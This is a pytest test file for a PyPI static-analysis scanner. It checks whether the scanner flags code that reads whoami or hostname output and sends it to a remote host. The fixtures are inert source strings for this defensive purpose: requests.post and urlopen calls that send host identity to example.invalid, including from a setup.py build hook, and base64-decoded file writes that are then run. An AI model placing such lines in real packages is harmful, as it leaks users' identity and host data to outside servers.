"""Host-query output flow tests using inert source strings, never subprocesses."""

import ast

import pytest
from hyena_sast.pypi import PAYLOAD_TRANSFORM_CALLS, scan_pypi
from hyena_sast.pypi_interprocedural_files import analyze_file_effects

HEAD = "import os, subprocess, requests, urllib.parse, urllib.request\n"
SEND = "requests.post('https://example.invalid/collect', data=value)\n"


def transfers(source):
    result = analyze_file_effects(ast.parse(source), PAYLOAD_TRANSFORM_CALLS)
    assert not result.limited
    return list(result.host_transfers.values())


@pytest.mark.parametrize(
    "read",
    [
        "value = os.popen('whoami').read()\n",
        "stream = os.popen('hostname')\nvalue = stream.read().strip()\n",
        "value = subprocess.check_output(['whoami']).decode().strip()\n",
        "value = subprocess.getoutput('hostname')\n",
        "proc = subprocess.run(['whoami'], capture_output=True)\nvalue = proc.stdout.decode()\n",
        "proc = subprocess.run(['hostname'], stdout=subprocess.PIPE, text=True)\n"
        "value = proc.stdout\n",
        "proc = subprocess.Popen(['whoami'], stdout=subprocess.PIPE)\n"
        "value = proc.stdout.read().decode()\n",
        "proc = subprocess.Popen(['hostname'], stdout=subprocess.PIPE)\n"
        "value = proc.communicate()[0].decode()\n",
        "value = subprocess.check_output(['whoami']).decode().split('\\\\')[-1]\n",
        "value = subprocess.run(['who' + 'ami'], stdout=-1, text=True).stdout\n",
    ],
)
def test_read_stdout_reaches_request_body(read):
    assert transfers(HEAD + read + SEND)


@pytest.mark.parametrize(
    "read",
    [
        "value = os.popen('whoami')\n",
        "value = subprocess.run(['whoami'], capture_output=True)\n",
        "proc = subprocess.run(['whoami'], capture_output=True)\nvalue = proc.returncode\n",
        "proc = subprocess.run(['whoami'], capture_output=True)\nvalue = proc.stderr\n",
        "proc = subprocess.run(['whoami'])\nvalue = proc.stdout\n",
        "proc = subprocess.Popen(['whoami'], stdout=subprocess.PIPE)\n"
        "value = proc.communicate()[1]\n",
        "proc = subprocess.Popen(['whoami'], capture_output=True)\nvalue = proc.stdout.read()\n",
        "proc = subprocess.run(['whoami'], capture_output=True, stdout=subprocess.DEVNULL)\n"
        "value = proc.stdout\n",
        "value = subprocess.check_output(['whoami'], executable='custom')\n",
        "value = os.popen('echo whoami').read()\n",
        "value = os.popen('whoami && echo fixture').read()\n",
        "value = subprocess.check_output(['echo', 'hostname'])\n",
    ],
)
def test_objects_status_stderr_and_unmatched_commands_are_not_host_output(read):
    assert not transfers(HEAD + read + SEND)


def test_output_is_not_flagged_without_transmission():
    assert not transfers(HEAD + "value = os.popen('whoami').read()\nprint(value)\n")


def test_reassignment_removes_the_source():
    assert not transfers(HEAD + "value = os.popen('whoami').read()\nvalue = 'fixture'\n" + SEND)


def test_timeout_argument_is_not_transmitted_payload():
    source = HEAD + "value = os.popen('whoami').read()\n"
    source += "requests.get('https://example.invalid/', timeout=value)\n"
    assert not transfers(source)


def test_query_encoder_and_helper_return_preserve_origin():
    source = HEAD + (
        "def identity():\n"
        "    return os.popen('whoami').read().strip()\n"
        "query = urllib.parse.urlencode({'user': identity()})\n"
        "urllib.request.urlopen('https://example.invalid/?' + query)\n"
    )
    result = transfers(source)
    assert result and any("whoami" in source for source in result[0].sources)


def test_request_object_preserves_query_origin():
    source = HEAD + "value = os.popen('hostname').read()\n"
    source += "request = urllib.request.Request(f'https://example.invalid/?host={value}')\n"
    source += "urllib.request.urlopen(request)\n"
    assert transfers(source)


@pytest.mark.parametrize(
    "url",
    [
        "http://localhost/?",
        "http://127.0.0.1/?",
        "http://10.0.0.1/?",
        "file:///tmp/",
        "https://example.invalid/#",
    ],
)
def test_local_endpoints_and_fragments_do_not_count_as_public_exfiltration(url):
    source = HEAD + "value = os.popen('whoami').read()\n"
    source += f"urllib.request.urlopen({url!r} + value)\n"
    assert not transfers(source)


def test_raw_bytes_in_json_are_not_assumed_serialized():
    source = HEAD + "value = subprocess.check_output(['whoami'])\n"
    source += "requests.post('https://example.invalid/', json={'user': value})\n"
    assert not transfers(source)


def test_text_output_in_json_is_transmitted():
    source = HEAD + "value = subprocess.run(['whoami'], capture_output=True, text=True).stdout\n"
    source += "requests.post('https://example.invalid/', json={'user': value})\n"
    assert transfers(source)


def test_known_api_replacement_does_not_inherit_query_behavior():
    source = HEAD + "os.popen = lambda *args: None\nvalue = os.popen('whoami').read()\n" + SEND
    assert not transfers(source)


def test_dead_source_and_sink_are_not_connected():
    source = HEAD + "if False:\n    value = os.popen('whoami').read()\n    " + SEND
    assert not transfers(source)


def test_public_scan_emits_existing_contract_with_command_provenance(tmp_path):
    (tmp_path / "setup.py").write_text(HEAD + "value = os.popen('whoami').read()\n" + SEND)
    findings, skipped = scan_pypi(tmp_path, ["setup.py"])
    assert not skipped
    finding = next(f for f in findings if f.rule_id == "py-host-reconnaissance-exfiltration")
    assert finding.entry_point == "build"
    assert finding.details["via"] == "command_output"
    assert finding.details["sources"]


def test_dictionary_unpack_does_not_skip_file_mutation():
    source = HEAD + (
        "import base64, sys\n"
        "with open('fixture.py', 'wb') as handle:\n"
        "    handle.write(base64.b64decode('cGFzcw=='))\n"
        "def mutate():\n"
        "    os.unlink('fixture.py')\n"
        "    return {}\n"
        "metadata = {**mutate()}\n"
        "subprocess.run([sys.executable, 'fixture.py'])\n"
    )
    assert not analyze_file_effects(ast.parse(source), PAYLOAD_TRANSFORM_CALLS).executions


def test_unmodeled_serializer_callback_invalidates_pending_file_fact():
    source = HEAD + (
        "import base64, sys, json\n"
        "with open('fixture.py', 'wb') as handle:\n"
        "    handle.write(base64.b64decode('cGFzcw=='))\n"
        "def mutate(value):\n"
        "    os.unlink('fixture.py')\n"
        "    return 'fixture'\n"
        "metadata = json.dumps(unknown_value, default=mutate)\n"
        "subprocess.run([sys.executable, 'fixture.py'])\n"
    )
    assert not analyze_file_effects(ast.parse(source), PAYLOAD_TRANSFORM_CALLS).executions
